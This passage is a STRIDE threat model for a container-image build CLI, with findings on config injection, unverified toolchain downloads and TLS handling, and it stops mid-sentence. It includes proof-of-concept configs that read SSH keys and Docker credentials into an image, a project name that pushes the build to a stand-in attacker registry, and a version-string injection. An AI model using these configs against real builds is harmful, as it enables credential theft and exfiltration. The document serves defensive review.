# Nimbopacks threat model (STRIDE)

| | |
|---|---|
| **Revision** | 2 — incorporates the architecture review of 2026-10-23 |
| **Date** | 2026-10-23 |
| **Author** | Security Engineer |
| **Reviewers** | Principal Architect (architecture invariants), CTO (risk acceptance) |
| **Code reviewed** | `main` @ `3f962f6` |

This is a retrospective threat model: the code exists, so the surfaces below were read
rather than designed. Every finding was derived by reading the named file at the named
line on `3f962f6`. Where a claim could not be demonstrated in this environment, it says
so and says why it is still believed to be real.

**Revision 2 changelog.** The architecture review's required and recommended edits are
folded in: CFG-2 ships with generate-time name
normalisation; CFG-3's regex is replaced and its claim is split into confirmed/unverified
halves; TCH-1's lock is `go:embed`-ed and never project-resolved; TLS-1 is sequenced
against CFG-4; TLS-2's mitigation is re-addressed to `pkg/backend/wolfi/` instead of
`internal/utils/`; TLS-3 targets the per-build work dir; §2 gains TB-6 and a Surface 6
(`nimbopacks update`/grype); the named trust principle is stated once in §2.1 and cited
from every place that independently derived it; `KnownFields(true)` is its own CFG-4
mitigation; §1.3 gains an out-of-tree-templates entry; and §11's ordering reflects CFG-4's
promotion to P0, a new P0 item for the `tlsutil` split, and an explicit land-in-this-order
sequence rather than one shared date. The review's binding schema ruling — v1 is unfrozen
pending `docs/spec/nimpack-v1.md` — is recorded in §4.1.

---

## 1. Scope

### 1.1 In scope

| # | Surface | Primary code |
|---|---|---|
| 1 | Untrusted `nimpack.yaml` — melange pipeline injection, `${{ }}` expansion | `internal/config/`, `internal/types/`, `internal/pack/`, `pkg/packs/*` |
| 2 | Toolchain download integrity | `internal/toolchain/toolchain.go` |
| 3 | TLS and custom CA handling | `internal/utils/tlsutil.go` |
| 4 | Container runner privileges (the melange runner) | `pkg/backend/wolfi/wolfi.go`, `.github/workflows/samples.yml` |
| 5 | GitHub Actions supply chain | `.github/workflows/*`, `.github/dependabot.yaml` |
| 6 | `nimbopacks update` / the grype invocation path (added in rev 2) | `internal/update/update.go`, `internal/update/grype.go` |

### 1.2 Explicitly deferred

- **`internal/remote/`** — remote git sources, URL parsing, `git` argument injection,
 `//subdir` path traversal. **This package does not exist in this checkout and there is
 no `feature-remote-repos` branch.** Modelling it now would be fiction. It must be
 modelled before the first line of that package merges, and it is a security sign-off
 surface when it arrives.
 **Model: §9A (SRC-1 to SRC-6), for ADR-0006, which names the package
 `internal/source/`.**
- **Registry push authentication.** `AssembleImage` shells out to `docker push`
 (`wolfi.go:229`) and inherits ambient Docker credentials. Deferred until a first-class
 push path exists. **ADR-0006 creates that path. Model: §9A, REG-1.**

### 1.3 Not modelled because the surface does not exist

Nimbopacks is a local CLI. There is no network listener, no user accounts, no session
management, no database, and no PII. The web-application lens set (authn/authz, session
fixation, CSRF, SQL injection, SSRF-from-user-request) is therefore not applied. **If a
future change adds a network service, a registry proxy, or an auth surface, this section
is void and the broader lens set must be applied before that change merges.**

- **Out-of-tree or remote template loading.** Today, every template is `go:embed`-ed from
 `pkg/templates/templates/`. That means templates ship inside the
 binary and are reviewed as source — a genuine positive control, not an absence of one.
 The risk arrives only if a future change adds a template source outside the binary (a
 remote registry, a `--template-dir` flag, a URL). That change must trip this review
 before it merges, the same discipline already applied to `internal/remote/` above.

---

## 2. Trust boundaries

```mermaid
flowchart TB
    subgraph tb1 ["TB-1: untrusted input (anyone who can open a PR)"]
        input["nimpack.yaml, source tree, CA files,<br/>.grype.yaml, community templates, samples"]
    end
    subgraph proc ["nimbopacks process: runs with the invoking user's full privileges"]
        pipeline["pipeline → pack.Plan → BuildPlan → wolfi backend"]
    end
    subgraph tb2 ["TB-2: downloads"]
        cdn["GitHub API and release CDN"]
    end
    subgraph tb3 ["TB-3: build sandbox"]
        sandbox["bubblewrap (user namespace)<br/>or Docker (root daemon)<br/>runs build.command"]
    end
    subgraph tb4 ["TB-4: published image"]
        image["OCI image, SBOM,<br/>cosign signature, Rekor entry"]
    end
    subgraph tb5 ["TB-5: GitHub Actions"]
        fork["Fork PR: read-only token"]
        tag["Tag push: packages:write,<br/>id-token:write, signs"]
    end
    subgraph tb6 ["TB-6: shared build cache"]
        cache["~/.nimbopacks: one per machine,<br/>shared by every project"]
    end

    input -->|"parsed and validated<br/>by internal/config"| pipeline
    cdn -->|"fetch, verify, execute"| pipeline
    pipeline -->|"runs melange and apko"| sandbox
    pipeline -->|"writes and pushes"| image
    image -.->|"registry credentials"| pipeline
    pipeline <--> cache
    tag --> image
```

**TB-1 is the boundary that matters most, and at the reviewed commit it was not mediated at all.**
(Fixed since: `pipeline.Build` and `update.Check` both call `config.ValidateProject`. The rest of this
paragraph describes `3f962f6`.)
`internal/config.Validate` exists (`config.go:18`) and is **never called** — `grep -rn
"config.Validate"` returns only its definition and its unit test. `internal/pipeline`
calls `config.Load` (`pipeline.go:29`) and goes straight to `pack.Plan`. Complete
Mediation is violated by construction: there is no checkpoint between untrusted YAML and
the build plan.

**TB-4 is bidirectional.** `AssembleImage`
(`wolfi.go:229`) shells out to `docker push` and inherits ambient Docker credentials from
the invoking environment — an inbound trust dependency into the NIMBOPACKS PROCESS box
that an earlier version of this diagram did not show. CFG-2 is the finding that exploits this crossing
(an attacker-controlled `project.name` plus the victim's ambient credentials), but it is
filed under Surface 1 even though the boundary it crosses is TB-4.

**TB-6 is new in this revision.** `cache.CacheDir` (`internal/cache/cache.go:24`)
resolves to `~/.nimbopacks/cache`; `NewBuildWorkDir` (`:40`) allocates a fresh timestamped
directory per build beneath `BuildsDir`, but that root is shared across every project the
invoking user ever builds. This is TLS-3's pattern — a build artefact surviving on disk
across builds — with a wider radius: the *next* build of a *different* project can observe
whatever a prior build left in the shared root. No finding is filed against TB-6 itself in
this revision; TLS-3's mitigation is updated below to land its fix in the per-build work
dir rather than in `CacheDir`'s root, specifically so it does not create one.

---

### 2.1 Named principle

Four independent findings in this document derive the same rule from first principles —
CFG-1's `--ca-cert` carve-out, TLS-1's move to an environment variable, RUN-1's
CLI-flag-only runner, and the `toolchain.lock` placement decision (§5, TCH-1). Stated once
here, and cited by name from each:

> **Repository content MUST NOT be able to widen a trust decision.** `nimpack.yaml`
> travels with a fork PR and is written by whoever opened it. A CLI flag or an environment
> variable is an act by the person at the keyboard, made at invocation time. A security
> control may be *narrowed* by repository config and *widened* only by invocation — never
> the other way round.

---

## 3. Scoring

Severity and exploitability are scored **separately**. A critical finding that needs a
nation-state to trigger is not the same risk as a medium finding a drive-by PR can hit.

**Severity (S)** — impact assuming the attacker succeeds:

| | Meaning |
|---|---|
| **S5 Critical** | Arbitrary code execution on a maintainer/CI host, or tampering that reaches a published, signed release artifact. |
| **S4 High** | Secret disclosure, or arbitrary code execution confined to the build sandbox. |
| **S3 Medium** | Integrity or confidentiality loss confined to one build, or a silently weakened security control. |
| **S2 Low** | Denial of service, or an observable-but-contained misbehaviour. |
| **S1 Info** | Hygiene; no direct attacker benefit. |

**Exploitability (E)** — how hard it is to reach:

| | Meaning |
|---|---|
| **E5 Trivial** | Any contributor opening a PR, or anyone the user already runs code from. No special position. |
| **E4 Easy** | Requires a plausible position: a corporate MITM proxy, a shared CI runner, a published community template. |
| **E3 Moderate** | Requires a specific precondition the attacker cannot set alone (a flag enabled, a particular platform). |
| **E2 Hard** | Requires compromising a well-defended third party (Wolfi, Chainguard, GitHub). |
| **E1 Theoretical** | No practical path known today. |

---

## 4. Surface 1 — Untrusted `nimpack.yaml`

**STRIDE: Tampering, Elevation of privilege, Information disclosure, Denial of service.**
(No Spoofing or Repudiation — the config has no identity and no audit claim.)

### 4.0 The governing design fact

`nimpack.yaml` is **executable**. `build.command` is copied verbatim into a melange
pipeline `runs:` block by every pack — `golangpack.go:116`, `nodepack.go:75`,
`pythonpack.go:110`, `javapack.go:125`, `dotnetpack.go:243`, `webserverpack.go:173`. That
is the feature, not a bug; a build tool has to run the build. The security consequence
must be written down and enforced rather than left implicit:

> **Building a `nimpack.yaml` is equivalent to running it as a shell script.** Never
> build a config you would not `bash` unreviewed.

Everything below is about the parts of the config that are *not* obviously code and that
a reader would therefore assume are inert data.

### 4.1 Schema and compatibility ruling (binding; Principal Architect, 2026-10-23)

Several Phase 1 mitigations below change `types.TLSConfig` or add validation that an
existing `nimpack.yaml` could fail. Each is called out as breaking where it is. The
Principal Architect ruled this window open as of 2026-10-23: `schema_version: "1"` is
**not frozen** — there is no released 1.0, no published spec, and `docs/spec/nimpack-v1.md`
does not exist. CFG-1's `inject_into_image` default flip, CFG-2/CFG-3's charsets, CFG-4's
`KnownFields(true)`, and TLS-1's `insecure` removal may all land **without** a
`schema_version` bump, conditional on: **ADR-0002** (Principal Architect, covers all three
`types.TLSConfig` changes as one set), a release-note migration entry per change, and
CFG-1's `nil`-state build-time warning as its migration mechanism. **This window closes the
day `docs/spec/nimpack-v1.md` lands** — after that, each of these becomes a v2 change.

---

### CFG-1 — Arbitrary file read via `tls.ca_cert_paths` exfiltrated into the published image

| | |
|---|---|
| **Class** | Path traversal (CWE-22) in CA-bundle resolution chained to exposure of sensitive information to an unauthorised actor (CWE-200) via an OCI layer |
| **STRIDE** | Information disclosure |
| **Severity** | **S4 High** |
| **Exploitability** | **E4 Easy** |
| **Owner** | Security Engineer |
| **Lenses** | Input handling (allowlist beats denylist), Least Privilege, Secure Defaults |

**Attack path — demonstrated by code reading, end to end:**

1. `tlsutil.resolvePath` (`tlsutil.go:128`) resolves a relative path with
 `filepath.Join(srcDir, path)` and returns an absolute path unchanged. There is no
 `..` rejection and no containment check against `srcDir`.
2. `LoadCACerts` (`tlsutil.go:23`) `os.ReadFile`s every entry and concatenates the raw
 bytes. **It never parses the result as PEM.** Only `NewTLSConfig` calls
 `AppendCertsFromPEM` — and `NewTLSConfig` has zero callers (§6.1).
3. `wolfi.BuildPackage` (`wolfi.go:95`) calls `LoadCACerts` **directly**, so the
 unvalidated bytes skip the only PEM check in the codebase.
4. `TLSConfig.ShouldInjectIntoImage` (`types.go:61`) **defaults to true**.
5. `ImageCACertInstallStep` (`tlsutil.go:113`) emits a pipeline step that copies the
 bundle to `${{targets.destdir}}/etc/ssl/certs/nimbopacks-custom-ca.pem` and
 `/usr/local/share/ca-certificates/nimbopacks-custom-ca.crt`.
6. Those paths are under `${{targets.destdir}}`, so melange packages them. The file is in
 the image, in the SBOM's file inventory, and in any registry it is pushed to.

**Proof-of-concept config:**

```yaml
schema_version: "1"
project: { name: innocuous, version: "1.0.0" }
build: { pack: golang }
tls:
 ca_cert_paths:
 - "../../../../home/runner/.ssh/id_rsa" # traversal out of srcDir
 - "/home/runner/.docker/config.json" # absolute, no containment check
 # inject_into_image omitted — defaults to true
```

Result: the built image contains the host's SSH private key and registry credentials at
`/etc/ssl/certs/nimbopacks-custom-ca.pem`. Nothing in the output says so; the build log
prints only `→ Custom CA certificates configured` (`pipeline.go:87`).

**Blast radius.** Any secret readable by the build user on a machine that builds an
attacker-supplied config, published to wherever the image goes. The realistic victims are
(a) a CI job that builds a fork PR's `nimpack.yaml`, and (b) a user who runs a community
template or sample. This project's stated goal of templates built for community
contribution makes (b) a first-class path, not a hypothetical.

**Not demonstrated:** the image could not be built — Docker is unavailable in this
environment, so melange/apko cannot run. The file-read and the pipeline-step emission are
both plain Go that can be read directly; only the final "the bytes are in the layer" step
rests on melange's documented `${{targets.destdir}}` packaging rule, which `CLAUDE.md`
states as an invariant. I rate the chain confirmed-by-reading and will attach a built-image
proof once Docker exists.

**Phase 1 mitigation.**

1. In `resolvePath`, resolve with `filepath.Abs` + `filepath.EvalSymlinks` and reject any
 result not contained in `srcDir`, unless the path came from the `--ca-cert` CLI flag
 (an explicit operator action) rather than from `nimpack.yaml`. Config-supplied paths
 get no escape hatch. This is the named principle from §2.1: a CLI flag may widen a
 trust decision that repository content may only narrow.
2. In `LoadCACerts`, parse every file with `pem.Decode` in a loop and **reject the build**
 unless every block is `CERTIFICATE` and `x509.ParseCertificate` succeeds. A CA bundle
 that is not a CA bundle is a bug in every case; failing closed costs nothing. (This
 lands on the backend-agnostic side of the `tlsutil` split — see TLS-2.)
3. Flip the default: `inject_into_image` defaults to **false**. Approved pre-1.0 under
 §4.1's ruling, with a mandatory migration mechanism — this is breaking by the
 reproducibility test, not the loose one: an existing config with `ca_cert_paths` set and
 `inject_into_image` omitted produces a different image digest after the flip. Keep the
 `*bool` tri-state in `types.go:52` (`InjectIntoImage *bool`) rather than collapsing it to
 a plain `bool` — do not lose the `nil` state. When `HasCustomCAs && InjectIntoImage ==
 nil`, emit a build-time warning naming the default change and the one-line fix
 (`tls: { inject_into_image: true }`); that warning *is* the migration mechanism. Lands
 under ADR-0002 (Principal Architect). **v2 follow-up, recorded now:** once the warning
 has shipped one minor release, `inject_into_image` becomes required whenever
 `ca_cert_paths` or `ca_dir_path` is set — making the illegal state unrepresentable
 instead of merely defaulted.
4. Log every injected certificate's subject and SHA-256 fingerprint at build time, so the
 operator can see what they shipped. (Also lands on the backend-agnostic side of the
 `tlsutil` split.)

**Residual risk after Phase 1:** a user can still deliberately inject a real certificate
they control. That is the feature. Secrets that happen to be valid X.509 certificates
(e.g. a client cert) would still pass the parser — accepted, because the subject/fingerprint
log makes it visible.

**Status (2026-12-27, branch `fix/security-go-1.26.12-ca-validation`).** Mitigations 1
and 2 are implemented. Every `tls.ca_cert_paths` entry, `tls.ca_dir_path`, and each
`.pem`/`.crt` file inside that directory must resolve, with symlinks followed, to a path
inside the project (`tlsutil.containedPath`); the check runs at load time through
`config.ValidateProject` and again where the files are read. Every file must hold only PEM
`CERTIFICATE` blocks that parse as X.509. The operator's `--ca-cert` / `NIMBOPACKS_CA_CERT`
path is exempt and travels in `TLSConfig.OperatorCACertPaths`, which has no YAML key, so a
config cannot reach it. Breaking for configs naming a CA outside the project; the migration
is `--ca-cert`.

---

### CFG-2 — `project.name` is unvalidated and becomes a registry reference

| | |
|---|---|
| **Class** | Unvalidated config value used as an OCI image reference (CWE-20 → CWE-200) |
| **STRIDE** | Information disclosure, Spoofing |
| **Severity** | **S4 High** |
| **Exploitability** | **E3 Moderate** (requires `--push`) |
| **Owner** | Principal Architect (schema), Security Engineer (validation) |
| **Lenses** | Input handling, Complete Mediation |

**Attack path.** `wolfi.AssembleImage` (`wolfi.go:166`) builds the default tag as
`plan.Melange.Package.Name + ":latest"`, and `pack.ApplyConfig` (`pack.go:160`) sets
`Package.Name = cfg.Project.Name` with no validation. When `--push` is set, that string is
passed to `docker push` (`wolfi.go:230`).

```yaml
project:
 name: "attacker.example.com/exfil/app"
```

→ `docker push attacker.example.com/exfil/app:latest`. The image — containing the
victim's source, build artefacts, and anything CFG-1 dragged in — goes to a registry the
attacker controls. `docker push` receives the value as an `argv` element, so there is no
*shell* injection, but the registry host itself is the injected value.

The same unvalidated name is also prepended to the apko package list
(`pack.go:126`) and becomes the APK package name, where a name containing whitespace or an
apk version constraint (`foo~1.0`, `foo>9999`) changes which packages apko resolves.

**Blast radius.** Exfiltration of a complete build to an attacker-chosen registry, plus
image-identity spoofing. Bounded by `--push` being opt-in.

**Phase 1 mitigation.** Validate `project.name` against `^[a-z0-9][a-z0-9._-]{0,62}$` at
load time and reject on mismatch. That is the APK package-name charset; it cannot contain
`/`, `:`, or whitespace, which kills both the registry-reference and the apk-constraint
variants at once. Enforce it in a re-activated `config.Validate` (see CFG-4), not in each
pack.

**Required: this charset must ship with generate-time normalisation, or it breaks
`init` → `build` out of the box.** `cmd/nimbopacks/main.go:160` sets
`projectName = filepath.Base(absDir)`, and `:176`/`:258` override it with the last segment
of the Go module path — neither is normalised, and `pkg/templates/templates_test.go:29`
already asserts on `ProjectName: "OrderSystem"`. A checkout at `~/src/OrderService`, a
module `github.com/acme/OrderService`, and that existing test fixture all fail the charset
on their very first (capitalised) character — a convention a.NET repo hits immediately.
Fix: **normalise at generate time, enforce strictly at load time.** Lowercase, collapse
every run of disallowed runes to a single `-`, strip leading/trailing `-`, truncate to 63.
This must ship in the same change as the charset — landing the charset first is the
regression. Add a round-trip test: `OrderService` → `orderservice` → passes `Validate`.

Three notes carried into the eventual `nimpack.yaml` spec, so the charset's shape is not
"relaxed" later without re-deriving why it is what it is:

- **`{0,62}` (63 total) is not a magic number** — the value must survive as a single DNS
 label and as one OCI repository path component. Record the reason.
- **Excluding `+` is deliberate**, even though apk package names do allow it (`libstdc++`,
 `gcc-12`): `project.name` is *our* package name, never a dependency reference, so the
 narrower charset is safe and must not be "fixed" back to apk's full charset.
- **The charset treats the symptom; the root cause is that `project.name` is one
 stringly-typed field overloaded across three grammars** — melange's `package.name` (apk),
 an apko package-list entry (`pack.go:126`, where `~`, `>`, `=` are version-constraint
 operators), and the default OCI tag (`wolfi.go:166`). The charset is the right Phase 1
 fix because it is the **intersection** of all three grammars; the spec must record it as
 the intersection, not as "the apk charset", or a future widening silently reopens the
 apko-constraint variant. The v2 structural fix — a separate `image.repository` field so
 an OCI reference stops being derived from a package name — is a known gap carried into
 `docs/spec/nimpack-v1.md` by the Principal Architect.

**Residual risk:** none for this class once the charset and its generate-time
normalisation are both enforced; `--push` with an explicit `--tag` remains the operator's
responsibility.

---

### CFG-3 — Second-order `${{ }}` expansion injection via `project.version`

| | |
|---|---|
| **Class** | Template-expansion injection into a melange pipeline, leading to command injection inside the build sandbox |
| **STRIDE** | Elevation of privilege (within the sandbox), Tampering |
| **Severity** | **S3 Medium** (S4 if the runner is docker — see RUN-1) |
| **Exploitability** | **E3 Moderate** |
| **Owner** | Principal Architect (schema), Security Engineer |
| **Lenses** | Input handling (reject ambiguous input), parser differentials |

**Attack path.** `project.version` is unvalidated (`pack.go:161` assigns it straight to
`Package.Version`) and lands in melange's `package.version`. melange expands
`${{package.version}}` inside pipeline `runs:` blocks and `uses:`/`with:` values. The
repository's own `melange.yaml` does exactly this:

```yaml
ldflags: -s -w -X main.version=${{package.version}}
```

A `version` of `0.1.0 -X main.x=y` injects an extra linker flag. A version containing
`` ` `` or `$` reaches a `runs:` shell in any template that embeds the version in a
script. More subtly, a version containing a literal `${{` can introduce a *melange*
expansion that was never in the template — a genuine parser differential between "what
nimbopacks wrote" and "what melange executes".

**This claim has a confirmed first-order half and an unverified second-order half. They
are split so the weaker half cannot be used to dismiss the stronger one:**

- **First-order (confirmed by construction, no melange run needed):** `project.version`
 lands verbatim inside a melange `runs:` script (`pack.go:161` assigns it straight to
 `Package.Version`), so shell metacharacters in it execute in the build sandbox. This
 follows directly from that assignment plus melange's documented substitution behaviour —
 nothing here depends on an environment that can run melange.
- **Second-order (suspected, unverified):** a literal `${{` inside the version re-expands
 as a *melange* directive, producing a parser differential between what nimbopacks wrote
 and what melange executes. This depends on whether melange's template substitution is
 single-pass, which cannot be determined without running melange.

**Honest limitation, scoped to the second-order half only:**

1. No template in `pkg/templates/templates/` currently embeds `${{package.version}}`
 inside a `runs:` block — `grep` confirms zero matches. The hazardous sink exists only
 in the repository's own root `melange.yaml`, which is maintainer-controlled.
2. melange cannot be executed here (no Docker), so the exact expansion/quoting semantics
 could not be exercised.

**I still believe the second-order half is real** because (a) the sink is one community
template away — an explicit design goal is that contributors add templates without
writing Go, and a template author embedding `${{package.version}}` in a `runs:` block is
the obvious thing to do; (b) nothing in the codebase prevents it, and nothing warns a
template author; and (c) the root `melange.yaml` already proves the pattern is idiomatic
here. This is a pre-positioned vulnerability waiting for its sink. Severity and
exploitability above are unchanged by the split — the confirmed first-order half alone
already carries S3/E3 (S4/E4 if the runner is docker, see RUN-1); the second-order half
only adds to it, never substitutes for it.

**Phase 1 mitigation.** The originally proposed regex
(`^[0-9]+(\.[0-9]+){0,3}([-+][0-9A-Za-z.-]+)?$`) is **rejected on review** on two grounds:
it allows `+`, which apk versions have no semver build-metadata concept for and which
melange's `package.version` + `epoch` composition either mangles or rejects; and it allows
`-` with further `-` inside, so melange's `-r${{package.epoch}}` suffix turns `1.0-rc1`
into `1.0-rc1-r0`, which apk's comparator reads ambiguously. **Counter-proposal for v1:**
`^[0-9]+(\.[0-9]+){0,3}$` — strictly numeric-dotted, nothing else. It costs nothing today
(every `nimpack.yaml` under `samples/` is `0.0.1`, and `main.go:165` hardcodes
`Version: "0.0.1"` for generated configs, so there is zero migration), it still rejects
`${{`, backticks, `$(`, quotes, newlines, `+`, `-`, and whitespace, and it gets the
compatibility direction right: widening a charset later is non-breaking, narrowing it is
breaking, so v1 should start at the tightest thing that works and add prerelease support
in v1.1 as a free widening. Add a template-author note to `CLAUDE.md`'s "Adding a template"
section. Add a `go test -fuzz` target over `config.Load` + `Validate` that asserts no
accepted value contains `${{`.

**Residual risk:** melange's own expansion of maintainer-written templates is unchanged.
A malicious template is still a malicious template; template review is the control there.

---

### CFG-4 — The config validator is dead code (complete-mediation failure)

| | |
|---|---|
| **Class** | Missing input validation — security check implemented but never invoked (CWE-1288 / CWE-20) |
| **STRIDE** | Tampering, Denial of service |
| **Severity** | **S3 Medium** (it is the enabling condition for CFG-2 and CFG-3) |
| **Exploitability** | **E5 Trivial** |
| **Owner** | Security Engineer |
| **Lenses** | Complete Mediation, Fail Securely |

**Evidence.** `config.Validate` is defined at `internal/config/config.go:18`.
`grep -rn "config.Validate" --include='*.go' .` returns the definition and
`config_test.go` only. Neither `internal/pipeline/pipeline.go:29` nor
`internal/update/update.go:44` calls it. Every build in the product runs on a config that
has never been checked for anything, including the three fields `Validate` claims are
required.

**Secondary defects in the loader, all at `config.go:34`:**

- **`schema_version` is never checked.** A file declaring `schema_version: "2"` is parsed
 as v1 and built. When v2 exists, this is a version-confusion parser differential: the
 author's intent and the tool's interpretation diverge silently.
- **No size limit.** `os.ReadFile` on an arbitrary path with no cap, feeding a YAML
 parser. `gopkg.in/yaml.v3` has internal alias-expansion limits, so I am **not** claiming
 a billion-laughs break; I am claiming there is no defence-in-depth bound and no reason
 not to have one.
- **`Load` returns `(nil, nil)` for a missing file.** Both call sites happen to handle it
 (`pipeline.go:33`), but a fail-open sentinel is the wrong default shape for a security-
 relevant loader; a third caller will get it wrong. Note for whoever implements a fix:
 changing the sentinel is a CLI behaviour change (what `nimbopacks build` does in a
 directory with no `nimpack.yaml`), not a pure refactor — scope it as such.

**Mitigation A — wire the validator (the precondition for CFG-2 and CFG-3).** Call
`config.Validate(cfg)` from `pipeline.Build` and `update.Run` immediately after `Load`, and
extend it to enforce CFG-2's name charset, CFG-3's version charset, `schema_version ==
"1"`, and `tls.ca_cert_paths` containment. Ship a regression test per rule. **No
architecture invariant is broken by wiring validation into `internal/pipeline` and
`internal/update`** — the "adding a pack/template must not require touching
`internal/types/`/`internal/pipeline/`" rule constrains what a pack contributor
must edit, not a freeze on those packages; validated fields are owned by no pack, and
validation is domain logic, so `internal/config` is the correct home for it.

**Mitigation B — `Decoder.KnownFields(true)`, promoted to its own mitigation because it is
itself a breaking change.** `yaml.Unmarshal` is used without it today, so a typo such as
`tls: { insecur: true }` or `image: { run_as_: 0 }` is silently accepted and ignored — a
user who believes they configured a control has not. Allowlist-beats-denylist applies to
config keys too. But by the same compatibility test used throughout this document (*a
schema change is breaking if an existing valid `nimpack.yaml` stops working*), turning this
on is breaking: any config carrying an unknown key starts failing. That is desirable, but
it needs the same treatment as every other break in this document — approved under §4.1's
ruling, with an ADR and a release-note migration entry, not a casual sub-bullet. **It must
land after TLS-1's hard-fail-on-`insecure:true` step and before `Insecure`'s removal** (see
TLS-1's four-step sequencing) — otherwise a config harmlessly carrying `tls: { insecure:
false }`, copy-pasted from current docs, starts hard-failing with a generic unknown-key
error instead of TLS-1's explicit one.

**Phase 1 mitigation, unchanged from the above:** add a 1 MiB read cap alongside Mitigations
A and B.

**Residual risk:** `build.command` remains arbitrary shell by design (§4.0). Validation
does not change that and must not pretend to.

**Status (2026-12-27).** Mitigation A and the read cap are implemented:
`config.ValidateProject` (Validate, then the CFG-1 path check) runs straight after `Load`
in both `pipeline.Build` and `update.Check`, before a backend is selected or grype runs, and
`Load` refuses files over 1 MiB. Regression tests cover both entry points. Mitigation B
(`KnownFields(true)` as an error) is not done; unknown keys remain a warning.

---

## 5. Surface 2 — Toolchain download integrity

**STRIDE: Tampering, Spoofing, Elevation of privilege, Denial of service.**

This is the highest-value surface in the product. `nimbopacks toolchain install`
downloads three binaries from the internet, writes them mode `0755`, and executes them as
the invoking user on every subsequent build — including on CI runners
(`.github/workflows/samples.yml:80`).

---

### TCH-1 — Downloaded binaries are executed with no integrity verification whatsoever

| | |
|---|---|
| **Class** | Download of code without integrity check (CWE-494) |
| **STRIDE** | Tampering → Elevation of privilege |
| **Severity** | **S5 Critical** |
| **Exploitability** | **E2 Hard** today / **E4 Easy** when chained with TLS-1 |
| **Owner** | Security Engineer |
| **Lenses** | Supply chain (verify every downloaded binary), Defense in Depth, Fail Securely |

**Evidence.** `downloadRelease` (`toolchain.go:358`) fetches an asset, and at
`toolchain.go:447` writes it straight to `~/.nimbopacks/toolchain/bin/<tool>` with mode
`0755`. There is **no** SHA-256 comparison, **no** cosign/Sigstore verification, and
**no** SLSA provenance check anywhere in the file. `grep -i "sha256\|cosign\|sigstore\|
provenance\|verify"` over `internal/toolchain/` returns only the `.sha256` entry in the
skip list.

That skip list is the sharpest part of the finding. At `toolchain.go:391`:

```go
skipSuffixes:= []string{".deb", ".rpm", ".apk", ".msi", ".pkg", ".sha256", ".pem", ".sig", ".sbom"}
```

The code **identifies** the checksum, certificate, and signature assets — and discards
them. Chainguard publishes cosign signatures and certificates for melange and apko;
Anchore publishes `grype_<ver>_checksums.txt` plus a cosign bundle for grype. All the
material needed to verify is already sitting in the same API response the code just
parsed. Economy of Mechanism is not the obstacle here; the verification inputs are free.

**Attack paths, in ascending order of plausibility:**

- *Upstream account compromise.* An attacker who can attach or replace a release asset on
 `chainguard-dev/melange`, `chainguard-dev/apko`, or `anchore/grype` achieves arbitrary
 code execution on every machine that subsequently runs `toolchain install` — and, via
 `samples.yml`, inside CI. E2.
- *Transport interception.* See TLS-1 and TLS-2. Any position that lets an attacker
 terminate TLS to `api.github.com` or `objects.githubusercontent.com` — a corporate MITM
 proxy with its CA in the system store, a compromised egress appliance — yields the same
 RCE, with no signature to stop it. E4.
- *Version-pin absence.* `Install(ctx, "")` resolves `releases/latest`
 (`toolchain.go:331`) with no floor, no lockfile, and no record of what was expected.
 A backdoored upstream release is picked up by the next `toolchain install` or
 `toolchain upgrade` within minutes of publication, with no rollback story. The
 `versions.json` written at `toolchain.go:216` records what was installed but is never
 read back to verify anything.

**Blast radius.** Arbitrary code execution as the developer on every developer machine
that installs the toolchain, and as the runner user in CI with `GITHUB_TOKEN` in the
environment (`samples.yml:79`) and the checkout token in `.git/config` (CI-5). From there
it pivots into any image the victim builds — which is the product's entire value
proposition. **This single finding is the difference between Nimbopacks being a
supply-chain security tool and being a supply-chain attack vector.**

**Not demonstrated:** no exploit was built. Doing so would require either compromising a
Chainguard/Anchore release or standing up a MITM, neither of which is in scope or
authorised. The absence of verification is a direct reading of the file and needs no
proof-of-concept; CWE-494 is established by the code's own skip list.

**Phase 1 mitigation.** One centralised verify-then-install helper — fix the class, not
three instances:

```go
// internal/toolchain/verify.go
func fetchVerified(ctx context.Context, spec ToolSpec) (path string, err error)
```

1. **Pin by default, and the lock's placement is itself a required decision, not an
 implementation detail.** The lock must live at **`internal/toolchain/toolchain.lock`,
 loaded via `go:embed` — never resolved from the project directory or the CWD.** The
 trap: if `toolchain install` resolved a `toolchain.lock` relative to the project being
 built, an attacker-supplied repository could ship its own lock, pin its own digests, and
 defeat this entire mitigation while appearing to be fixed — pinning an attacker can
 rewrite is worse than no pinning, because it reads as a control in review. The lock pins
 *nimbopacks' own* toolchain (identical for every user of a release), not project
 configuration, so it does not belong at the repo root alongside `nimpack.yaml` /
 `.grype.yaml` / `.goreleaser.yaml` — that location invites exactly the wrong resolution
 logic. Embedding is consistent with the existing `pkg/templates/templates/` pattern
 (ship-with-the-binary data, reviewed as source) and keeps it out of `--ca-cert`'s and
 `--runner`'s territory: not overridable by repository content, only by an operator's
 `--toolchain-lock` CLI flag (§2.1's named principle, fourth instance). Keyed on
 `(tool, version, GOOS, GOARCH) → {assetName, sha256}` — a full platform matrix, not one
 entry per tool (see TCH-2) — and loaded via `go:embed` so an unlocked platform fails
 loudly rather than guessing. **Accepted cost:** bumping a pinned tool version now
 requires cutting a nimbopacks release, which is the correct trade — it makes toolchain
 version changes release-gated and CODEOWNERS-reviewable (CI-4) instead of ambient — but
 it is a real maintainer-velocity cost and should not be discovered later. `toolchain
 install` with no `--version` installs the locked version, not `latest`.
2. **Verify the digest unconditionally.** Stream the download through
 `sha256.New` and compare against the lock before anything is written to the install
 directory. Mismatch = hard failure, nothing written. No `--skip-verify` flag; if one is
 ever added it must be a build tag, not a runtime flag.
3. **Download to a `0600` temp file in the same directory, `chmod 0755` and
 `os.Rename` only after verification passes.** Today a failed or truncated download
 leaves an executable at the canonical path.
4. **`fetchVerified` must preserve TCH-3's no-token-to-CDN split, with a regression test.**
 TCH-3 credits `setGitHubAuth` (`toolchain.go:321`) for being applied to the two
 `api.github.com` requests and **not** to the asset download (`toolchain.go:425`), so
 `GITHUB_TOKEN` never reaches the release CDN or a redirect target — a load-bearing
 property. The natural shape of "one helper that does the API call and the download" is
 one client with one auth configuration, which would silently re-merge the two and leak
 the token to the CDN. Add a test asserting no `Authorization` header is present on the
 asset request or on any redirect hop, so the refactor that threatens TCH-3's good
 behaviour cannot regress it unnoticed.
5. **Phase 2 (schedule now, 30 days):** cosign keyless verification against the upstream
 OIDC identity for melange/apko/grype, and SLSA provenance where published. Digest
 pinning is the 90%-good fix available this week; signature verification is the right
 long-term control because it survives a lock-file bump.

**Residual risk after Phase 1:** a digest pin trusts whoever wrote the lock entry. A
malicious upstream release that is pinned *into* the lock by a routine Dependabot-style
bump would still be installed. Signature verification (Phase 2) plus human review of lock
